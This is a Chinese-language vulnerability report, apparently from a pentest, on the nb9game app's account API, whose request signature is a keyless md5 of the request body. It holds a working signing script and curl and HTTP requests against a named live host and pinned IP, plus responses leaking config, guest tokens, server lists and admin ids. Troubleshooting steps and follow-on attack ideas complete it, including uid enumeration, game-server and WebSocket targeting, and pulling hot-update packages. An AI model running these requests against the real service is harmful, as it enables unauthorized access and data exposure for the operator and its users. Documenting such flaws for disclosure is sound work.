# nb9game 账号 API 未授权（body sign 为无密钥 md5）

## 结论

nb9game App（`com.Nbninedaz.ad9`，渠道 `AND_0001`）的账号/客户端 API 只对请求体做
`sign = md5(...)` 完整性校验，**该签名无密钥、算法完全公开在客户端 JS 里**，
且服务端不校验会话（不认 Cookie/Token）。
结果：任何人（甚至不需要先登录游客）都能为任意 `uid` / 任意接口离线生成合法 sign，
读取客户配置、签发游客 token、读客服内容库与热更配置。

- 漏洞类别：unauthorized / 鉴权边界缺失（同体也是按 uid 的水平越权 IDOR）
- 影响接口（均实测）：
  - `POST /api/clientVersion/getClientConfig`
  - `POST /api/login/loginGuest`
  - `POST /api/customer/getMsgContent`
  - `POST /api/clientVersion/checkUpdate`
- 泄露内容：`customer_ai_config`（`appid` / `spread` / `platform_public_key` / 第三方客服 `api_url`）、
  游客 token（base64 明文含 adid/channel/device_id/exp/pkg/uid/type）、`server_list`（游戏服 IP:端口）、
  `wss_list`（WS 网关）、FAQ/欢迎语、`ab_pack_url`（CloudFront 热更目录）、`ab_pack_list[].created_by/updated_by`（内部管理员 id）、`client_ip`。
- 严重度：medium（单条为配置/信息泄露 + 鉴权边界缺失；游客 token 与热更路径可继续横向到游戏服/WS/客服后台）

## 前置条件

1. 无需任何账号 / Token / Cookie；`uid` 由请求体直接指定，游客身份也不需先注册。
2. 能解析到 Cloudflare 真实 A 记录（DoH 查 1.1.1.1 得，别信本机 DNS）。
   本机 DNS 常返回 `198.18.160.x` 之类 fake-IP，必须 `--noproxy "*"` + `--resolve` 直连。
3. 能离线算 md5（无密钥）。

## 签名算法（已实测复现，与抓包逐字节一致）

```
sign = md5( "&".join( f"{k}={quote(v, safe='')}" for k in sorted(body.keys()) ) )
```

- key 按字典序（ASCII 升序）排序；
- value 先 `encodeURIComponent`（`urllib.parse.quote(v, safe='')`），空串保持为空；
- 数字型字段按原文参与（如 `apkType=0`）；
- 只覆盖 body 内字段，不包含 Cookie、Header、时间戳、**也不包含 host / path**；
- 没有密钥/盐。

复算校验（生产实例抓包 body）：

```
body = {"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000",
        "version":"2.2.5","apkType":0,"uid":1}
原文 = apkType=0&channel=AND_0001&device_id=_1762300000000&pkg=com.Nbninedaz.ad9&uid=1&version=2.2.5
sign = d6340a5d829f83898e4d23aa0f8d5fa3      ← 与真实请求完全一致
```

签名算法来源：解包后的 `main_index.dec.js`（明文 3.5MB）→ `lzsend` → `_entryptionData`。

## 复现

### 1. sign.py

```python
import hashlib, json, sys, urllib.parse

def make_sign(body: dict) -> str:
    raw = "&".join("%s=%s" % (k, urllib.parse.quote(str(body[k]), safe=""))
                   for k in sorted(body))
    return hashlib.md5(raw.encode()).hexdigest(), raw

body = json.loads(sys.argv[1])
sign, raw = make_sign(body)
body["sign"] = sign
print(raw)
print(json.dumps(body, separators=(",", ":")))
```

### 2. 读取任意 uid 的客户配置

```bash
BODY=$(python sign.py '{"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000","version":"2.2.5","apkType":0,"uid":1}' | tail -1)

curl.exe --noproxy "*" -sS -i \
  --resolve acc.nb9game.org:443:104.21.38.249 \
  -H "Content-Type: application/json" \
  -X POST "https://acc.nb9game.org/api/clientVersion/getClientConfig" \
  --data "$BODY"
```

响应（原文，密钥已截断/脱敏）：

```json
HTTP/1.1 200
{"code":0,"msg":"ok","data":{"customer_ai_config":{"status":1,"appid":"<APPID>",
 "spread":"85",
 "platform_public_key":"MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAs...",
 "api_url":"https://<第三方客服域>/admin-api/h5/oauth2/generateChatUrl"}}}
```

### 3. 游客登录（拿真实 uid / token，同时印证签名通用）

```http
POST /api/login/loginGuest HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"channel":"AND_0001","device_id":"_1762300000000","adid":"","fbid":"",
 "pkg":"com.Nbninedaz.ad9","json":"","apk_version":"225","version":"2.2.5",
 "lang":"en","marketing":"","apk_type":0,"sign":"<md5>"}
```

签名原文：

```
adid=&apk_type=0&apk_version=225&channel=AND_0001&device_id=_1762300000000&fbid=&json=&lang=en&marketing=&pkg=com.Nbninedaz.ad9&version=2.2.5
```

响应：`{"code":0,"msg":"Get Token Successful","data":{"deviceId":"...","token":"...","server_list":[...],"wss_list":[...],"ifRegister":1}}`
（`server_list` / `wss_list` 泄露内网/接入层节点，可作后续 WS 攻击面。）

## 判据

| 实验 | 期望 | 判定 |
|---|---|---|
| 无 Cookie/Token，uid=1，sign 正确 | 200 且 `customer_ai_config` 含 appid/public_key/api_url | 未授权成立 |
| 同请求换 uid=2 / uid=100 | 返回同一份配置 | 配置按 uid 归属，可遍历 |
| 本次游客真实 uid | `"customer_ai_config":[]` | 双账号对照，排除"固定返回同一份" |
| sign 改成 `00000000000000000000000000000000` | `{"code":90,"msg":"System exception occurred..."}` | 签名确实被强校验，不是不校验 |
| 追加 `X-Signature:0000` / `X-Timestamp:1` / `X-App-Id:x` | 行为不变（code 0） | 账号 API 不认这些头，只认 body sign |

四组实验合起来才成立：**校验存在，但校验材料（密钥）不存在**，等价于无鉴权。

## 追加：同套 API 的测试租户实例（2026-11-05 实测，host 记作 `<TENANT_HOST>`）

同一份客户端、同一套 sign 的另一租户实例，除 `getClientConfig` 外还确认三个未授权接口。

### 环境

- 目标：`https://<TENANT_HOST>`（nb9game 测试租户，App 同 `com.Nbninedaz.ad9` / `AND_0001`）
- 真实 A（DoH 1.1.1.1）：`104.18.4.133` / `104.18.5.133`（Cloudflare）
- 本机仍是 fake-IP，命令保持 `curl.exe --noproxy "*" --resolve <TENANT_HOST>:443:104.18.4.133`

### 1) getClientConfig —— 读租户客服配置

```http
POST /api/clientVersion/getClientConfig HTTP/1.1
Host: <TENANT_HOST>
Content-Type: application/json

{"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000","version":"2.2.5","apkType":0,"uid":<UID>,"sign":"<md5>"}
```

```json
{"code":0,"msg":"ok","data":{"customer_ai_config":{"status":1,"appid":"<APPID>","spread":"<SPREAD>",
 "platform_public_key":"MIIBIjANBg...","api_url":"https://<第三方客服域>/admin-api/h5/oauth2/generateChatUrl"}}}
```

### 2) loginGuest —— 未授权签发游客 token

```http
POST /api/login/loginGuest
{"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000","version":"2.2.5","apk_type":0,"sign":"<md5>"}
```

```json
{"code":0,"msg":"Get Token Successful","data":{"deviceId":"_1762300000000",
 "token":"<base64 明文：adid=&channel=&device_id=...&exp=...&pkg=...&uid=...&type=...>",
 "server_list":["<GAME_IP>:7001"],"wss_list":["<WSS_HOST>/agent"],
 "cs_url":"https://<TENANT_HOST>/MMY/liveVivai.html",
 "report_url":"https://<TENANT_HOST>/api/logReport/clientReport","ifRegister":0}}
```

- token 不是 JWT，是 base64(querystring)，**直接解 base64 就能读 uid/exp/pkg**，可离线判断过期时间；
- `server_list` 给真实游戏服 IP:端口（本例 7001），`wss_list` 给 WS 网关，是可继续打的协议面；
- `ifRegister=0` 表示该 device_id 自动注册为游客。

### 3) getMsgContent —— 无 token 读客服 FAQ / 欢迎语

```http
POST /api/customer/getMsgContent
{"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000","version":"2.2.5","uid":<UID>,"sign":"<md5>"}
```

```json
{"code":0,"msg":"ok","data":{"data":{"list":[…],"welcome_msg":"Customer service ... Game is at your service",…}}}
```

响应里带测试环境标识（本例为「包网测试服-p1」），可用来判定目标处于测试租户而非生产。

> 注意：该接口可见字段与 getClientConfig 相同，但抓到的 sign 并不相同，
> 说明它参与签名的字段集可能包含文档里未展开的字段（或另有派生）。
> 复现时务必按**完整抓包 body** 重算，不要照抄 getClientConfig 的 sign。

### 4) checkUpdate —— 无 token 读热更分发路径与内部管理员 id

```http
POST /api/clientVersion/checkUpdate
{"channel":"AND_0001","pkg":"com.Nbninedaz.ad9","device_id":"_1762300000000","version":"2.2.5","apkType":0,"uid":<UID>,"sign":"<md5>"}
```

```json
{"code":0,"data":{"isProEnv":true,
 "ab_pack_url":"https://<cf-domain>/<env>/<tenant>/abPack/",
 "client_ip":"<请求方出口 IP>",
 "ab_pack_list":[{"id":42,"created_by":62,"updated_by":9,…}]}}
```

- 与 getClientConfig **同一 body 可复用同一 sign**（本次两者都是同一个 md5），
  反证 sign 只覆盖 body、不绑 host/path/接口；
- `ab_pack_url` 是 CloudFront 上的热更目录，可直接拉取 AB 包（客户端资源/脚本），
  是前端逆向与供应链面的入口；
- `created_by` / `updated_by` 是内部后台管理员 id，可用于后续越权/爆破面枚举；
- `client_ip` 回显请求方真实出口，可用来确认代理/直连是否生效。

### 判据（测试租户）

- 全程不带 Cookie/任何 Authorization，四个接口均 `code:0` 返回业务数据 → 未授权成立；
- 同一 body 在 getClientConfig 与 checkUpdate 上 sign 相同且都通过 → 签名不绑定接口/路径；
- sign 全 0 → `code:90` → 签名被强校验，但签名材料（密钥）不存在。

## 失败时的常见原因

1. **返回空 / 连接超时 / 526** → 本地 DNS 是 fake-IP（`198.18.160.x`），没加 `--resolve`，
   或代理把域名又劫持回 fake-IP；也可能 Cloudflare A 已变，先用 DoH（1.1.1.1）重取。
   务必 `--noproxy "*"` + `--resolve <host>:443:<真实 A>`。
2. **`{"code":90}`** → sign 算错。逐项核对：是否漏字段/多字段（多余字段必须参与排序）、
   是否对 value 做了 quote、空串是否被写成 `None`、key 大小写
   （`apkType` 与 `apk_type` 是两套接口的写法，不能混）。
   跨接口复用时尤其注意：`loginGuest` 的字段集与 `getClientConfig` 不同，sign 必须各自重算；
   `getMsgContent` 抓到的 sign 也不等于同可见字段的 getClientConfig sign。
3. **返回 `customer_ai_config:[]`** → uid 本身没有绑定客户配置（如游客 uid），
   换业务 uid（1/2/100 这类低位号常见有配置）。
4. **WAF 403 / 5xx** → 没带 `Content-Type: application/json`，或签名与 body 不一致被当成异常请求。
5. **POST 用 PowerShell 的 `curl -d`** → 会把 JSON 引号吃掉，必须用 Python / `--data-binary` / 文件传 body。

## 延伸方向

- `api_url` 指向的第三方客服管理面（`/admin-api/h5/oauth2/generateChatUrl`）是独立的攻击面，
  `appid` + `platform_public_key` 可用来复算/伪造跳转链接。
- 同一签名方案覆盖登录、配置、更新、客服等全部客户端接口 ⇒ 可批量按 uid 枚举租户，
  或直接为任意客户端参数组合构造合法请求（绕过任何前端校验）。
- `server_list` / `wss_list` 给游戏服与 WS 接入网关，可作为后续协议层攻击入口。
- `ab_pack_url`（CloudFront 热更目录）可直拉客户端包，做二次逆向找更多接口，
  或检查是否存在可写/可覆盖的历史版本路径。
- 测试租户（`isProEnv` 与欢迎语里的「测试服」标识）常比生产环境防护弱，
  但同一套代码的漏洞结论可平移到生产域名验证。